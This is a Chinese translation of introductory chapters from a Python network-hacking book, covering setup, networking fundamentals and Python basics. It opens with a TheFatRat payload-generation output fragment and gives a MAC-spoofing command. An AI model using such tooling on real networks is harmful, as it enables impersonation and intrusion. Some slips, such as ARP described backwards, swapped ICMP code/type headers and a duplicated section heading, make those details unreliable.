# Python 高级攻击与防御：高级渗透测试的 Python 工具与资源


```
[TheFatRat]-[1]-[menu]
> Generating Payload
and 1 compatible encoders
Attempting to encode payload with 1 iterations of generic/none
generic/none succeeded with size 974 (iteration=0)
generic/none chosen with final size 974
payload size: 974 bytes
```

## 安装

**摘要** 本章将说明源代码可以在哪些操作系统上运行，你需要哪个版本的Python，以及如何安装额外的Python模块。最后但同样重要的是，我们将讨论一些搭建完整开发环境的可能方案。如果你已经熟悉Python编程语言，可以跳过这个介绍性章节，不会错过任何内容。

### 1.1 合适的操作系统

是的，我知道这个小节的标题可能会引发争论。它只是为了说明本书的源代码可以在哪些操作系统上运行。作者使用内核版本为2.6.x和3.x的GNU/Linux系统进行开发，但除了关于蓝牙的章节外，大部分源代码也应该能在BSD或Mac OS X系统上运行。如果你成功在其他系统上运行了源代码，作者会很乐意收到你的简短邮件。当然，所有其他评论或批评也同样欢迎。

### 1.2 合适的Python版本

Python 3已经发布多年了。然而，我们仍将使用Python 2.7，因为我们使用的几乎所有模块都只适用于这个Python版本。2.5和2.6版本也应该可以工作，但作者并未测试过。

要检查你的系统上安装了哪个版本的Python，请执行以下命令

```
python --version
Python 2.7.2
```

如果输出版本低于2.5，你应该考虑升级Python。如果你的版本是3.x，可以考虑并行安装Python 2.7，但那时你可能需要将解释器路径从/usr/bin/python更改为/usr/bin/python2或/usr/bin/python2.7。

### 1.3 开发环境

作者更喜欢GNU/Emacs (www.gnu.org/software/emacs) 作为开发环境，因为他认为其编辑和扩展能力无与伦比。Emacs支持所有常见功能，如语法高亮、代码补全、代码模板、调试器支持、PyLint集成，并且得益于Rope、Pymacs和Ropemacs，它拥有Python最好的重构支持之一。

如果你想尝试Emacs及其功能，作者建议安装出色的扩展集Emacs-for-Python，可从gabrielelanaro.github.com/emacs-for-python下载。得益于大量可用插件，Emacs也可以用作电子邮件和新闻组客户端、IRC或Jabber聊天工具、音乐播放器，以及语音支持、集成Shell和文件浏览器等附加功能，甚至还有俄罗斯方块和围棋等游戏。有些人甚至认为Emacs不是一个IDE，而是一个完整的操作系统，并将其用作初始化进程。

当然，控制台编辑器的一个好替代品是Vim (www.vim.org)。作者不喜欢争论，所以如果你不了解Emacs或Vim，可以都试试。它们都很棒！Vim包含现代IDE的所有功能，可扩展，完全可通过键盘快捷键控制，并提供GUI版本。

如果你想使用那些功能齐全的现代IDE，那么可以看看Eclipse (www.eclipse.org) 配合PyDev (pydev.org)。Eclipse也具有所有常见功能，以及代码大纲、更好的集成调试支持，以及看似无穷无尽的有用插件，如用于绘制UML图的UMLet或完美集成缺陷跟踪系统的Mylyn。

作为纯GUI IDE的替代方案，你也可以看看Eric4 (eric-ide.python-projects.org) 和Spyder (code.google.com/p/spyderlib)，它们也包含所有常见功能，外加调试器、PyLint支持和重构。

如果你没有那么多资源和RAM用于编程任务，但需要GUI，那么Gedit可能是你的选择。然而，你应该用一堆插件来扩展它：Class Browser、External Tools、PyLint、Python Code Completion、Python Doc String Wizard、Python Outline、Source Code Comments和Rope Plugin。

安装可能有些麻烦，功能也不如其他候选者完整。然而，Gedit使用的RAM只有Eclipse的十分之一。

最终选择权在你。如果你不想选择或尝试所有可能性，你应该首先尝试Eclipse与Pydev的捆绑包，可从Aptana (aptana.com/products/studio3) 下载。你很可能会喜欢它。

### 1.4 Python模块

Python模块可以在Python包索引[pypi.python.org](http://pypi.python.org)中找到。新模块可以通过以下三种方式之一安装：

1.  下载源代码归档文件，解压并执行神奇的一行

    ```
    python setup.py install
    ```

2.  使用easy_install

    ```
    easy_install <modulname>
    ```

3.  尝试使用pip。也许你需要先安装像`python-pip`这样的包才能使用它。

    ```
    pip install <modulname>
    ```

你应该使用`pip`，因为它还支持卸载和升级一个或所有模块。你还可以导出已安装模块及其版本的列表，在另一个系统上重新安装它们，可以搜索模块等等。

哪些工具和代码片段需要哪些Python模块，将在章节开头或代码片段的描述中说明（如果该模块仅用于该代码）。这样，你将只安装你真正想使用的模块。

## 面向新手的网络知识

**摘要** 计算机网络是信息时代的血管，协议是网络的语言。本章描述网络基础知识，从硬件开始，经过拓扑结构，到以太网/IP/TCP网络中最常见协议的功能，直至中间人攻击。适用于所有想要重建或刷新其网络知识的人。

### 2.1 组件

要构建计算机网络，当然需要一些硬件。根据网络类型，除了计算机和网卡，你还需要电缆、调制解调器、老式的香蕉盒声耦合器、天线或卫星接收器，以及路由器（第2.14节）、网关（第2.13节）、防火墙（第2.18节）、网桥（第2.15节）、集线器和交换机。

**集线器**只是一个简单的盒子，你将网线插入其中，它会将所有信号复制到所有连接的端口。这个特性可能会导致网络流量激增。这就是为什么集线器如今很少使用的原因。相反，大多数时候你会看到**交换机**构成网络的核心。集线器和交换机的区别在于，交换机记住连接到端口的网卡的MAC地址，并且只将流量发送到其目标端口。MAC地址将在第2.4节中更详细地解释。

### 2.2 拓扑结构

你可以用不同的方式布线和构建计算机网络。如今最常见的变体是所谓的**星型网络**（见图2.1），其中所有计算机都连接到一个中心设备。缺点是这个设备是单点故障，如果它丢失，整个网络就会崩溃。这个缺点可以通过使用冗余（多个）设备来规避。

另一种可能性是将所有计算机一个接一个地连接成一长排，即所谓的**总线网络**（见图2.2）。这种拓扑结构的缺点是每台计算机必须有两张网卡，并且根据目的地，流量会通过网络中的所有计算机进行路由。如果其中一台计算机故障或负载过高，其后的连接就会丢失。

作者在这个十年里只见过少数总线网络，它们都由两台直接连接的计算机组成，以保证时间关键或流量密集的服务，如数据库复制、应用服务器集群或备份服务器同步。在所有情况下，使用总线网络的原因都是为了降低星型网络的负载。

最后一种变体是**环型网络**（图2.3），顾名思义，它将所有计算机连接成一个环。环型网络与总线网络有相同的缺点，不同之处在于，只要网络能够反向路由流量，当一台计算机丢失时，网络只会部分失效。作者没有见过生产环境中的环型网络，但一些聪明人低声说它是ISP和大公司使用的骨干网拓扑结构。

此外，人们经常读到**LAN**（局域网）、**WAN**（广域网），有时甚至**MAN**（城域网）。LAN是一个本地网络，通常局限于一栋建筑、一层楼或一个房间。

在现代网络中，大多数计算机通过一个或多个交换机连接在LAN上。通过路由器或VPN（见第2.17节）连接的多个LAN称为MAN。如果网络跨越多个国家甚至整个世界，如互联网，则定义为WAN。

### 2.3 ISO/OSI 层模型

根据纯粹的 ISO/OSI 层模型理论，计算机网络在技术上被划分为七层（见图 2.4）。

表 2.1 OSI 层

| OSI 层 | 层名称 | 任务 |
| :--- | :--- | :--- |
| 1 | 物理层 | 电缆、天线等 |
| 2 | 数据链路层 | 在两台计算机之间建立点对点连接 |
| 3 | 网络层 | 提供目标系统的寻址 |
| 4 | 传输层 | 确保数据按正确顺序接收，并在数据包丢失时支持重传 |
| 5 | 会话层 | 用于寻址单个应用程序（例如使用端口） |
| 6 | 表示层 | 数据格式转换（例如字节序、压缩、加密） |
| 7 | 应用层 | 定义实际服务的协议，如 HTTP |

每一层都有明确定义的任务，每个数据包在操作系统内核中依次通过这些层，直到到达其操作的层（表 2.1）。

### 2.4 以太网

你是否在商店里购买过“普通”的网线或网卡？那么你几乎有 100% 的概率拥有的是以太网硬件，因为以太网是当今使用最广泛的网络技术，其优势巨大。你会看到具有不同速度限制的网络组件，如 1、10、100 MBit 或千兆位，并且以太网可以使用不同类型的电缆构建，如同轴电缆（老式）、双绞线（常见）或光纤（适合数据需求大的用户）。

双绞线电缆可以分为 **STP**（屏蔽双绞线）和 **UTP**（非屏蔽双绞线）两种变体，以及直通线和交叉线。

STP 和 UTP 电缆的区别在于 UTP 电缆的线芯没有屏蔽，因此与 STP 电缆相比质量较低。如今商店里的新电缆应该都是 STP 的。

直通线和交叉线可以通过观察电缆的插头来区分。如果线芯的颜色顺序相同，则是直通线；否则是交叉线。**交叉线**用于直接连接两台计算机，**直通线**用于将计算机连接到集线器或交换机。现代网卡可以自动交叉线芯，因此交叉线正在逐渐被淘汰。

以太网中的每个网卡都有一个全球唯一的 MAC 地址，用于在网络上寻址设备。**MAC 地址**由六个两位十六进制数组成，用冒号分隔（例如 aa:bb:cc:11:22:33）。

一个常见的误解是，在本地 TCP/IP 网络中，计算机是通过其 IP 地址被访问的；实际上，这是通过 MAC 地址实现的。另一个常见的误解是 MAC 地址无法被欺骗。操作系统负责将 MAC 地址写入以太网帧头，而像 GNU/Linux 或 *BSD 这样的系统在其基础系统中提供了使用一条命令更改 MAC 地址的方法。

```
ifconfig eth0 hw ether c0:de:de:ad:be:ef
```

### 2.5 VLAN

除了源和目标 MAC 地址外，以太网帧头（见图 2.5）还包含一个类型字段和一个校验和。类型字段定义了紧随以太网之后的协议，例如 0x0800 代表 IP，0x0806 代表 ARP。

最后但同样重要的是，应该解释一下 CSMA/CD 这个术语。CSMA/CD 代表载波侦听多路访问/冲突检测，它描述了计算机如何通过以太网发送数据。首先，它侦听线路上是否有人正在发送数据。如果是这样，它就等待几秒钟随机时间，然后重试。如果信道空闲，它就通过网络发送数据。如果两个站点同时传输数据，就会发生冲突，因此每个发送站点之后都必须侦听以检测冲突，然后随机等待几秒钟并重新传输数据。

### 2.5 VLAN

VLAN（虚拟局域网）在逻辑基础上分隔多个网络。只有同一 VLAN 上的设备才能相互看到。VLAN 的发明是为了独立于物理硬件定义网络结构、为连接设置优先级以及最小化广播流量。它们并非出于安全考虑而开发，但 VLAN 可以增强安全性是一个常见的误区。不要依赖这个误区，因为存在多种方法可以绕过 VLAN 的隔离（见第 4.5 节）。

交换机以两种不同的方式实现 VLAN：通过使用 IEEE 802.1q 帧头（见图 2.6）对数据包进行标记（该帧头插入在以太网帧头之后），或者简单地通过端口定义。802.1q 是一种较新的变体，允许创建跨越多个交换机的 VLAN。

### 2.6 ARP

ARP（地址解析协议）在第 2 层（以太网）和第 3 层（IP）之间进行转换。它用于将 MAC 地址解析为 IP 地址。反向操作则由 RARP（反向地址解析协议）完成。ARP 帧头的结构如图 2.7 所示。

假设一个源主机（192.168.2.13）第一次尝试与目标主机（192.168.2.3）通信，那么它会通过广播地址（见第 2.7 节）大声喊出类似以下内容：“你好，我是鲍勃，向所有人广播！我想和爱丽丝说话！谁有爱丽丝的 MAC 地址？！”

用以太网术语来说，它看起来像这样：

```
ARP, Request who-has 192.168.2.3 tell 192.168.2.13, length 28
```

目标主机（192.168.2.3）现在会尖叫着回应“嘿，那是我！”，并将其 MAC 地址发送给请求主机（192.168.2.13）。

```
ARP, Reply 192.168.2.3 is-at aa:bb:cc:aa:bb:cc, length 28
```

### 2.7 IP

IP 与以太网一样，是一种无连接协议，这意味着它不知道数据包之间的关系。它用于在第 3 层定义源和目标主机，通过路由数据包（见第 2.14 节）在两个通信伙伴之间找到（最快的）路径，并使用 ICMP（第 2.8 节）处理错误。一个著名的错误示例就是“主机不可达”数据包。

除此之外，它还通过将大于 MTU（最大传输单元）的数据包切割成更小的数据包来处理分片。最后但同样重要的是，它通过帧头中的 TTL（生存时间）实现了一种超时机制，从而避免了无尽的网络循环。每个被称为“跳”的主机在数据包经过时都会将 TTL 减一，如果 TTL 达到 0，数据包就应该被丢弃，并且源主机会通过 ICMP 收到一个错误信息。

如今，IP 有两个版本：IPv4 和 IPv6。这两个协议差异很大，不仅在于 IP 地址的大小。IPv6 可以通过所谓的可选报头进行扩展，仅 IPv6 本身就可以写满一整本书。本书仅涵盖 IPv4，因为它仍然是最常见的版本。

IPv4 帧头如图（图 2.8）所示。

首先，我们想看看 IP 网络寻址是如何工作的。一个 IPv4 地址（例如 192.168.1.2）由 4 个字节组成，用点分隔。一个字节等于 8 位，因此 IPv4 地址的每个数字最大可以是 2 的 8 次方，即 256，所以它实际上从零开始，最大不能超过 255。

除了 IP 地址，每个 IP 网络节点还需要一个子网掩码（最常见的是 255.255.255.0）。子网掩码定义了网络的大小，并用于计算网络起始地址。网络的第一个 IP 称为网络起始地址，最后一个称为广播地址，两者都不能被主机使用，因为它们具有特殊功能。发送到广播地址的数据包会被转发到网络上的每个主机。

如果一台计算机想通过 IP 网络与另一台计算机通信，它首先会使用其 IP 地址和子网掩码计算其网络起始地址。假设该计算机的 IP 是 192.168.1.2。用二进制表示是：

```
11000000.10101000.00000001.00000010
```

子网掩码 255.255.255.0 的二进制形式是：

```
11111111.11111111.11111111.00000000
```

现在，使用二进制 AND 运算组合这两个地址，这意味着在两个数字都为 1 的位置上保持为 1，否则替换为 0。最终你会得到图 2.9 中的数字。

```
11000000.10101000.00000001.00000000
```

计算为十进制是 192.168.1.0，即网络起始地址。

图 2.8 IP 帧头

| 0 | 4 | 8 | 16 | 19 | 32 位 |
|---|---|---|---|---|---|
| 版本 | 帧头长度 | 服务类型 | 总长度 |
| 标识 | 标志 | 分片偏移 |
| TTL | 下一协议 | 校验和 |
| 源地址 | | |
| 目标地址 | | |
| 选项 | | |
| 载荷 | | |

### 2.8 ICMP

ICMP（互联网控制消息协议）被IP用于错误处理。因此，它在头部设置了一个类型字段和一个代码字段来定义错误。其头部结构如图2.10所示。

大多数读者都熟悉由`ping`程序发送的著名ICMP回显请求数据包，该程序期望收到回显响应，以测试计算机是否可达并测量网络延迟。其他ICMP消息包括重定向主机，用于告知主机有更优的路由器可到达其目的地。表2.2列出了所有类型和代码的组合。

### 2.9 TCP

TCP（传输控制协议）提供会话管理。一个新的TCP会话通过著名的三次握手（见图2.13）来初始化。TCP为所有数据包编号，以确保它们按照源系统发送的相同顺序被处理。目的主机在检查校验和后发送确认，让源主机知道数据包已正确接收，否则源主机会重发该数据包。最后但同样重要的是，TCP通过端口号来寻址主机上的程序。发送实例的端口称为源端口，接收实例的端口称为目的端口。常用的应用协议如HTTP、FTP、IRC等，其默认端口号低于1024，例如HTTP服务器通常监听80端口。

一个典型的TCP头部如图2.11所示。

除了端口，还需要了解**TCP标志**（见表2.3）、序列号、确认号和窗口大小。标志用于会话管理，以建立或销毁连接，并指示目的主机以更高优先级处理数据包。

**序列号**用于将接收到的数据包按发送方发送的相同顺序排序，并检测丢失的数据包。每个数据包都有一个独立的编号，每传输一个字节，该编号就递增一。

**确认号**，顾名思义，是向对方确认已正确收到具有特定序列号的数据包。因此，它使用序列号并加一。**确认号包含的是下一个期望的序列号。**

窗口大小定义了操作系统已接收但尚未处理的数据包的缓存大小。窗口大小为零表示发送方压力较大，请求对方友好地减慢甚至停止发送更多数据包，直到收到更大的窗口大小。

此外，窗口大小还定义了接收窗口。**主机接受所有序列号小于确认号 + 窗口大小的数据包**（图2.12）。

TCP连接的建立分为三个动作，即**三次握手**（见图2.13）：首先，发起计算机发送一个设置了SYN标志的数据包，并沿用我们的示例，其初始序列号为1000。初始序列号必须尽可能随机，以避免盲IP欺骗攻击，即攻击者在无法读取网络流量的情况下猜测序列号。

目的主机响应一个设置了SYN和ACK标志的数据包。它选择5000作为初始序列号，确认号则包含源主机的序列号加一（1001）。

最后但同样重要的是，源主机发送一个最终数据包，设置了ACK标志（但未设置SYN），并使用SYN/ACK数据包的确认号作为其序列号，同时使用前一个数据包的序列号加一作为确认号。这完成了三次握手。从此以后，双方发送的数据包都将设置ACK标志。

如果数据包到达一个关闭的端口，根据RFC793，目的主机必须发送一个RST数据包。这向源主机发出信号，表明请求无效。如今许多防火墙（见第2.18节）违反了这一标准，它们要么简单地静默丢弃数据包，要么甚至生成虚假的ICMP消息。这种行为只对攻击者有用，可以用来确定防火墙的厂商甚至版本，这些都是攻击的宝贵信息。

### 2.10 UDP

UDP（用户数据报协议）与TCP一样，是传输层的协议，但与TCP不同，它缺乏会话支持，因此被归类为无状态协议。此外，它不关心数据包的丢失或顺序，仅通过端口实现程序的寻址。典型的UDP头部如图2.14所示。

UDP的工作原理是“发送后不管”，主要用于流媒体服务，如网络广播或电视，但它也是DNS最常用的传输协议。UDP的优势在于其头部为数据包增加的大小较小，因此速度要快得多。

### 2.11 示例网络

以太网/TCP/IP网络是当今人们听到“网络”一词时首先想到的，因为它是最常见的网络类型。它由五层构成，而不是ISO/OSI模型的理论七层。简要回顾一下：**以太网**位于**第2层**，**IP**（互联网协议）位于**第3层**，**TCP**（传输控制协议）或**UDP**（见第2.10节）位于**第4-6层**，而**HTTP**、**SMTP**、**FTP**等服务位于**第7层**。

#### 表2.2 ICMP代码/类型

| 代码 | 类型 | 名称 |
|---|---|---|
| 0 | 0 | 回显应答 |
| 3 | 0 | 网络不可达 |
| 3 | 1 | 主机不可达 |
| 3 | 2 | 协议不可达 |
| 3 | 3 | 端口不可达 |
| 3 | 4 | 需要分片 |
| 3 | 5 | 源站路由失败 |
| 3 | 6 | 目的网络未知 |
| 3 | 7 | 目的端口未知 |
| 3 | 8 | 源主机被隔离 |
| 3 | 9 | 网络管理禁止 |
| 3 | 10 | 主机管理禁止 |
| 3 | 11 | 网络服务不可用 |
| 3 | 12 | 主机服务不可用 |
| 3 | 13 | 通信管理禁止 |
| 3 | 14 | 主机优先级冲突 |
| 3 | 15 | 优先级被剥夺 |
| 4 | 0 | 源站抑制 |
| 5 | 0 | 重定向网络 |
| 5 | 1 | 重定向主机 |
| 5 | 2 | 重定向服务网络 |
| 5 | 3 | 重定向服务主机 |
| 6 | 0 | 备用主机地址 |
| 8 | 0 | 回显请求 |
| 9 | 0 | 路由器通告 |
| 10 | 0 | 路由器选择 |
| 11 | 0 | 生存时间超时 |
| 11 | 1 | 分片重组超时 |
| 12 | 0 | 参数问题 |
| 12 | 1 | 缺少选项 |
| 12 | 2 | 长度错误 |
| 13 | 0 | 时间戳请求 |
| 14 | 0 | 时间戳应答 |
| 15 | 0 | 信息请求 |
| 16 | 0 | 信息应答 |
| 17 | 0 | 地址掩码请求 |
| 18 | 0 | 地址掩码应答 |
| 30 | 0 | 路由跟踪转发 |
| 30 | 1 | 数据包被丢弃 |
| 31 | 0 | 数据报转换错误 |
| 32 | 0 | 移动主机重定向 |
| 33 | 0 | IPv6 你在哪 |
| 34 | 0 | IPv6 我在这 |
| 35 | 0 | 移动注册请求 |
| 36 | 0 | 移动注册应答 |
| 37 | 0 | 域名请求 |
| 38 | 0 | 域名应答 |
| 40 | 0 | 错误的安全参数索引 |
| 40 | 1 | 认证失败 |
| 40 | 2 | 解压缩失败 |
| 40 | 3 | 解密失败 |
| 40 | 4 | 需要认证 |
| 40 | 5 | 需要授权 |

#### 表2.3 TCP标志

| 标志 | 功能 |
| :--- | :--- |
| SYN | 请求建立新连接 |
| ACK | 确认收到数据包 |
| RST | 取消连接尝试（通常在主机尝试连接关闭端口时发送） |
| FIN | 正常关闭已建立的连接（必须得到对方确认） |
| URG | 将数据包标记为紧急 |
| PSH | 指示接收方以更高优先级处理数据包 |

### 2.12 架构

让我们看看一个HTTP数据包是如何依次通过所有这些层的。在我们的示例中，我们想要获取www.springer.com的首页。首先，我们的计算机会将URL www.springer.com解析为以下组成部分：HTTP作为要使用的应用层协议，主机名www，域名springer，顶级域名——简称TLD——（com），以及我们试图获取的资源，在本例中是/。

掌握了这些信息后，我们的计算机会构建以下HTTP头（第7层）：

```
GET / HTTP 1.1
Host: www.springer.com
```

接下来我们转向TCP（第4-6层）。它通过使用三次握手建立一个连接，寻址目标端口80（HTTP）和一个随机源端口，以将浏览器与网络连接起来。

IP（第3层）认识到它不能使用www.springer.com进行寻址，因为它只能使用IP地址，如62.50.45.35，因此它会进行DNS查询以解析主机名对应的IP地址。我们将在第6章了解更多关于DNS的知识。现在IP检查目标主机是否与我们的计算机在同一网络中。事实并非如此，因此需要查询路由表以获取下一跳的地址。目标网络没有条目，因此使用默认网关将数据包发送到外部世界。最后但同样重要的是，IP将用于发送数据包的网卡地址写入源地址，然后我们的数据包就传输到了下一层。

在第2层，数据包由以太网协议接收。ARP负责解析目标IP地址的MAC地址，并将其保存在ARP缓存中，这确保了它不必为每个数据包都向网络询问。以太网将出站网卡的MAC地址作为源地址写入头部，并将数据包转发到最后一层（物理层），在本例中是网卡的驱动程序，它会将数据包转换为0和1，并在介质上传输。

从客户端的角度来看，网络可以有两种逻辑结构：客户端/服务器或点对点（p2p）。

**客户端/服务器架构**（例如HTTP）由一台实现一个或多个服务的计算机（服务器）和另一台使用服务的计算机（客户端）组成。

客户端发送请求，如果服务器喜欢请求的格式并认为客户端有权提出请求，就会用响应来回答。

在**点对点架构**（例如文件共享）中，所有计算机都是平等的。每个人都可以同时提供和使用服务。

大多数网络连接依赖于客户端/服务器架构。

### 2.13 网关

网关将一个网络与一个或多个其他网络连接起来。网关最常见的任务是作为所谓的“默认网关”，即所有不匹配计算机路由表中任何其他本地路由的数据包都被发送到的路由器。
如今，网关管理着局域网（LAN）与互联网的连接，因此等同于路由器。几十年前，网关负责在不同类型的网络（如以太网和令牌环网）之间进行转换。

### 2.14 路由器

观察路由器，你至少可以区分两种类型：由你的互联网服务提供商（ISP）管理的互联网路由器，以及将你的局域网连接到互联网并希望保护你免受大多数攻击的家庭路由器。
家庭路由器也常被称为网关，因为它们管理着一个网络与另一个网络的交互。它们接收所有应发送到互联网上某台计算机的内部主机数据包，将从ISP获得的自己的公共IP地址作为源地址写入其中，然后将它们转发到ISP的下一个路由器。
互联网路由器也转发数据包，但它们这样做是依赖于一个或多或少庞大的路由表。它们没有静态路由表，而是使用不同的协议，如RIP、OSPF和BGP，在彼此之间共享路由信息，并找到到达所需目的地的最短或最快路径。
借助命令`traceroute`，可以确定数据包在自己的计算机和目标主机之间经过的所有互联网路由器，至少如果路由器对某些数据包做出响应的话。

```
traceroute www.springer.com
traceroute to www.springer.com (62.50.45.35)
 1  192.168.1.1 (192.168.1.1)  1.167 ms
 2  xdsl-31-164-168-1.adslplus.ch (31.164.168.1)
 3  * * *
 4  212.161.249.178 (212.161.249.178)
 5  equinix-zurich.interroute.net (194.42.48.74)
 6  xe-3-2-0-0.fra-006-score-1-re0.interroute.net (212.23.43.250)
 7  ae0-0.fra-006-score-2-re0.interroute.net (84.233.207.94)
 8  ae1-0.prg-001-score-1-re0.interroute.net (84.233.138.209)
 9  ae0-0.prg-001-score-2-re0.interroute.net (84.233.138.206)
10  ae2-0.ber-alb-score-2-re0.interroute.net (84.233.138.234)
11  static-62-50-34-47.irt.net (62.50.34.47)
12  static-62-50-45-35.irt.net (62.50.45.35)
```

### 2.15 网桥

网桥是一个第2层路由器，有时充当防火墙。

### 2.16 代理

代理从客户端接收请求，并将它们发送到目标主机，假设自己是请求的真正来源。它与路由器的不同之处在于它在第4-6层（TCP/UDP）直到第7层（应用层）上起作用，而不是像路由器那样在第3层上起作用。
大多数代理还能够深入理解它们所处理的协议。这样，它们可以抑制客户端可能试图通过其端口使用的其他协议，并过滤危险/不需要的内容，如垃圾邮件和恶意软件。此外，代理可以强制用户在允许使用其服务之前通过密码或智能卡进行身份验证。
通常，代理必须由用户明确配置。例如，Web代理被插入到浏览器的配置中，但存在一种特殊类型的代理，其中路由器或防火墙（第2.18节）会自动将连接重定向通过代理，而用户并未意识到。这种代理称为透明代理。如今，大多数互联网服务提供商出于性能原因，至少在HTTP端口上使用这种代理。代理在其硬盘上缓存所有静态Web内容，如图像和视频。在一些国家，透明代理也用于审查和监视互联网访问。
一些Web代理在HTTP头中插入一个PROXY-VIA条目，从而让用户知道他的连接流经这些代理以及代理的IP地址。在透明代理中，这个头的存在不太可能，可能是配置错误或系统管理员疏忽的提示。
感兴趣的读者可以，例如，使用以下脚本获取其浏览器发送给每个他们使用的Web服务器的所有HTTP信息的概览：www.codekid.net/cgi-bin/env.pl

### 2.17 虚拟专用网络

虚拟专用网络（VPN）是一组安全机制的集合，它们的共同点是通过使用加密和/或认证来保护连接。几乎所有VPN都支持保护对整个网络的访问，并且得益于强大的密码学，也能防止间谍活动和篡改。因此，它在协议栈的第3层、第4层或第7层上运行。通常可以说，VPN拦截连接的层次越深，它就越安全，因为它可以防止每一层上的攻击。
典型的协议或协议栈是IPsec、PPTP和OpenVPN。它们大多用于连接外部机构，并整合移动办公人员（通过移动互联网连接连接到公司网络的员工）。

### 2.18 防火墙

防火墙既不是一个产品，也不是一个带有许多闪烁LED的小巧神奇盒子，即使更多的IT安全公司试图让你这么认为。**防火墙是一个安全概念**。它用于保护网络和计算机免受攻击，其有效性仅取决于其组件的组合。

防火墙的典型组成部分包括数据包过滤器、入侵检测系统、入侵预防系统、日志分析器、持续的系统更新、病毒扫描器、代理、蜜罐和/或VPN。

**数据包过滤器**在第3层和第4层工作，并根据其规则集决定哪些数据包应被允许通过、丢弃、拒绝或重定向。

**入侵检测系统**可以分为两种不同类型：主机入侵检测系统和网络入侵检测系统。主机入侵检测系统（简称HIDS）通过例如持续检查所有文件和目录是否与加密校验和数据库匹配，来定位对本地计算机的成功攻击。

网络入侵检测系统（NIDS）则检测网络流量中的攻击，并且可以同时在所有层上运行。其功能可以与病毒扫描器相媲美，因为它搜索已知攻击的特征。此外，它还有可能学习网络中哪些流量被归类为正常流量，异常检测组件会对与之不同的数据包发出警报。

NIDS识别的攻击可以通过**入侵预防系统（IPS）**来阻止。在最简单的情况下，它只是将攻击IP地址插入到要阻止的IP列表中，数据包过滤器将丢弃来自它们的所有数据包。注意：这不是处理攻击的最佳方式。一个聪明的攻击者可以伪造来自合法和重要系统的数据包，从而完全切断你的网络连接。因此，最好是重写攻击数据包，使其无法再造成任何损害，或者至少保护某些IP地址不被列入黑名单。

**蜜罐**是一个模拟的服务器或整个模拟的网络，提供易于攻破的服务。根据其目的，它用于将脚本小子和破解者从生产系统中引开，作为一个预警系统，并记录和分析新的破解技术、病毒、蠕虫代码等。

最后但同样重要的是，最重要的组件：持续的系统升级和补丁工作流程！没有最新的安全更新，你永远无法获得真正的安全。防火墙由软件组成，就像一台普通的台式电脑。

### 2.19 中间人攻击

中间人攻击（简称 MitM 攻击）的行为类似于代理，但其基础并非用户自愿。因此，一些人将 ISP 的透明代理视为一种中间人攻击。

所有 MitM 攻击的共同点是，它们会将受害者的流量部分或全部重定向到攻击者自身，然后再将其转发到真实目的地（见图 2.15）。

这可以通过不同的技术实现，例如 ARP 缓存投毒（第 4.2 节）、DNS 欺骗（第 6.7 节）或 ICMP 重定向（第 5.10 节）。

攻击者不仅可以窃取包括用户名和密码在内的所有流量，还可以随意丢弃连接并操纵内容以欺骗受害者。

## Python 基础

**摘要** Python 是一种动态脚本语言，旨在易于学习和阅读。它的名字源自英国喜剧团体“蒙提·派森”，因此用 Python 编程理应充满乐趣！

### 3.1 万事开头难

为了证明上述陈述并非空话，让我们在终端或控制台中执行 `python` 来启动交互式 Python shell。现在你应该会看到一个等待输入的提示符，它会立即执行你输入的所有 Python 命令，那么让我们开始吧！

```
>>> ska = 42
>>> print "The answer to live, the universe and everything is " + str(ska)
```

愿作者不会因打破神圣的“hello world”示例而遭天谴。这两行代码展示了 Python 编程的许多特性。
语句 `ska = 42` 定义了一个变量 `ska` 并赋予其值 42。42 是一个数字，而计算机在某种程度上是一个巨大、邪恶的计算器，它只认识数字，因此数字有不同的种类（见第 3.3 节）。一开始，只需要知道对于 Python 来说，数字与用引号或单引号括起来的字符串是不同的东西。
函数 `print` 将其作为参数接收的文本显示在屏幕上，而函数 `str` 则预先将数字 42 转换为字符串，因为你不能将不同的数据类型相加。这对于数字、字符串和对象都适用。不同的数字类型可以相互运算，并在内部转换为最精确的数字类型。
下一个示例展示了在 Python 中编写简短但高度可读代码的可能性。试着猜猜以下几行代码会做什么：

```
>>> for line in file("test.txt"):
...     words = line.split(" ")
...     print " ".join(reversed(words))
```

如果你猜到这会逐行读取文件 test.txt，将每行拆分成单词，并将它们以相反的顺序写到屏幕上，那么你就猜对了。试试用 Java 或 C 语言来做这个！

此外，上述示例还展示了 Python 的一些特性，例如强制代码缩进来定义代码块，这也增强了代码的可读性。

需要指出的是，这个简短的介绍并不声称完整或让你成为 Python 大师，它只是教你足够的知识，以便能够理解本书中的源代码示例。如果你想了解更多关于 Python 的知识，作者推荐 Springer 出版的 *Python 3* 一书（ISBN 978-3-642-04376-5）。

### 3.2 Python 哲学

Python 背后的设计原则和哲学可以在 PEP-20 “Python 之禅”中找到，如果你在 Python shell 中输入以下命令，就可以看到它。

```
>>> import this
The Zen of Python, by Tim Peters

Beautiful is better than ugly.
Explicit is better than implicit.
Simple is better than complex.
Complex is better than complicated.
Flat is better than nested.
Sparse is better than dense.
Readability counts.
Special cases aren't special enough to break the rules.
Although practicality beats purity.
Errors should never pass silently.
Unless explicitly silenced.
In the face of ambiguity, refuse the temptation to guess.
There should be one-- and preferably only one --obvious way to do it.
Although that way may not be obvious at first unless you're Dutch.
Now is better than never.
Although never is often better than *right* now.
If the implementation is hard to explain, it's a bad idea.
If the implementation is easy to explain, it may be a good idea.
Namespaces are one honking great idea -- let's do more of those!
```

作者认为最重要的原则是：

- 1. “自带电池”
- 2. “我们都是成年人”
- 3. “应该有一种——最好只有一种——显而易见的方法”

“自带电池”意味着 Python 的默认库中包含了常见编程问题的解决方案，例如发送电子邮件、获取网页甚至访问 sqlite 数据库。
得益于“我们都是成年人”这一原则，Python 不会强制保护你的类以及其他人的类。你可以在运行时修改或添加类。

### 3.3 数据类型

计算机程序最重要的东西是数据。没有数据，你就无法读取、操作和输出任何内容。数据可以有不同的类型和结构。
Python 区分字符串和数字数据类型。字符串是字符、单词或整个文本块，数字可以是自然数或浮点数。

```
python
>>> "hello world"
>>> 1
>>> 2.34567890
```

字符串可以用单引号或双引号括起来。跨越多行的文本必须用三个双引号定义。

```
"""Some really big and long
text that spreads more than one
line but should still be readable
on a small terminal screen"""
```

数据类型可以转换为其他类型。你已经看到，如果你想将数字与字符串组合，必须先转换数字。以下内置函数可用于转换：**str()**、**int()** 和 **float()**。

```
f = 42.23
i = int(f)
```

如果想完全精确，应该说 Python 只知道一种叫做 object 的数据类型。所有其他类型，如字符串、整数、浮点数或更特殊的类型如 HTTP 响应和 TCP 数据包，都继承自它。对象究竟是什么以及面向对象编程如何工作，超出了这个简短介绍的范围，也不需要理解后续页面的源代码。
有三种数据类型有些不寻常：

